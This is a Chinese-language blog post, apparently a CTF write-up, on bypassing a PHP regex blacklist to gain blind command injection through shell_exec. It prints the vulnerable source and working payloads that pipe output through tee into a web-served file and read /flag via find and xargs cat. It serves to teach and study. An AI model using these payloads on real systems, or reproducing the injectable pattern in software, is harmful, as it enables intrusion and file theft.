---
layout:     post
title:      "没有分号，也能把 flag 读出来"
subtitle:   "一次 PHP 黑名单命令注入的无回显利用"
date:       2026-12-30 19:05:00 +0800
author:     "CTF之路"
header-img: "img/post-bg-2015.jpg"
catalog: true
tags:
    - Web
    - CTF
---

首页直接把源码贴了出来，连「找注入点」这一步都省了：

```php
<?php
error_reporting(0);
highlight_file(__FILE__);
function strCheck($cmd)
{
    if(!preg_match("/\;|\&|\$|\x09|\x26|more|less|head|sort|tail|sed|cut|awk|strings|od|php|ping|flag/i", $cmd)){
        return($cmd);
    }
    else{
        die("i hate this");
    }
}
$cmd=$_GET['cmd'];
strCheck($cmd);
shell_exec($cmd);
?>
```

![题目首页源码](/img/in-post/php-blacklist-rce/01-source.png)

两件事一眼就能定下来：一是 `shell_exec` 没有 `echo`，命令执行了也看不到输出；二是 `strCheck` 只对着 `$cmd` 这个**字符串**做正则匹配，拦了分号、与号、美元符、制表符，外加一串常用命令和 `flag` 字样，但完全没碰管道符 `|`，也没碰重定向、换行这些 shell 语法。

先确认黑名单真的在工作，请求 `?cmd=cat /flag`，页面末尾多出一行 `i hate this`：

![黑名单拦截](/img/in-post/php-blacklist-rce/02-blocked.png)

有意思的是它拦的是 `flag` 这个单词本身，不是 `/flag` 这个路径。也就是说，真正要读文件时，只要命令里不出现这五个字母，正则就管不着。

无回显 RCE 的第一步永远是找个能看回显的地方。`shell_exec` 的当前工作目录恰好就是站点根目录，所以把输出用管道交给 `tee`，落成一个静态文件，再直接访问它就行：

```bash
?cmd=ls -la / | tee z.txt
```

然后打开 `/z.txt`，根目录一览无余，`flag` 文件就躺在最上层，45 字节：

![根目录回显](/img/in-post/php-blacklist-rce/03-ls-root.png)

到这一步别急着 `cat /flag`——那样会被黑名单直接拦掉。可以先用文件大小确认目标，顺便验证不写 `flag` 字样也能精确定位：

```bash
?cmd=find / -maxdepth 1 -type f -size 45c | xargs wc -c | tee z.txt
```

![按大小定位目标](/img/in-post/php-blacklist-rce/04-find-size.png)

找到之后把 `wc -c` 换成 `cat`，同一条命令直接读内容：

```bash
?cmd=find / -maxdepth 1 -type f -size 45c | xargs cat | tee z.txt
```

再访问 `/z.txt`，拿到 `flag{30d4d78d-6092-42f1-92f1-70a6f963816b}`。靶机重部署后 flag 会变，思路不变。最后顺手 `rm -f z.txt` 把临时回显文件清掉，别给同实例留垃圾。

回头看，这题的突破点不在绕过多少个字符，而在分清两层：正则挡的是请求参数里的字面量，shell 解析的是另一套语法；只要 `|` 还在、Web 目录还能写，无回显就等于有回显。
